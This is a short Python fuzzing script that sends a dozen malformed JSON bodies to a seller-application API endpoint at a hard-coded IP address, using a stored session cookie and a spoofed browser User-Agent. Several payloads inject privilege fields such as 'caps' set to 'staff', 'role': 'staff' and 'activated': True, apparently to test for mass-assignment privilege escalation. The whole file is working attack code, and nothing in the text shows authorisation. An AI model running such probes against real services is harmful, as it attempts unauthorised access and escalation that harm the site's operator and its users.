import json, urllib.request, urllib.error, time
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=open('fuzz/lsid.txt').read().strip()
H={"User-Agent":UA,"Cookie":"lsid="+lsid,"Content-Type":"application/json"}
def post(payload):
    r=urllib.request.Request(B+"/api/seller/apply", data=json.dumps(payload).encode(), headers=H)
    time.sleep(0.45)
    try:
        with urllib.request.urlopen(r, timeout=25) as resp: return resp.status, resp.read().decode()[:200]
    except urllib.error.HTTPError as e: return e.code, e.read().decode()[:200]
    except Exception as e: return -1, str(e)
tests=[
 ("store_obj", {"store":{"name":"X","status":"active","activated":True,"caps":["seller","staff"]},"profile":{"description":"x"}}),
 ("store_list", {"store":["X",{"activated":True}],"profile":{"description":"x"}}),
 ("store_int", {"store":1,"profile":{"description":"x"}}),
 ("store_null", {"store":None,"profile":{"description":"x"}}),
 ("profile_str_json", {"store":"X","profile":"{\"description\":\"x\",\"caps\":[\"seller\",\"staff\"],\"role\":\"staff\"}"}),
 ("profile_list_pairs", {"store":"X","profile":[["description","x"],["caps",["seller","staff"]],["role","staff"]]}),
 ("profile_list_dicts", {"store":"X","profile":[{"description":"x"},{"caps":["staff"]}]}),
 ("profile_num", {"store":"X","profile":42}),
 ("profile_null", {"store":"X","profile":None}),
 ("no_profile", {"store":"X"}),
 ("no_store", {"profile":{"description":"x"}}),
 ("empty", {}),
]
for name,p in tests:
    st,b=post(p)
    print(name, st, b)
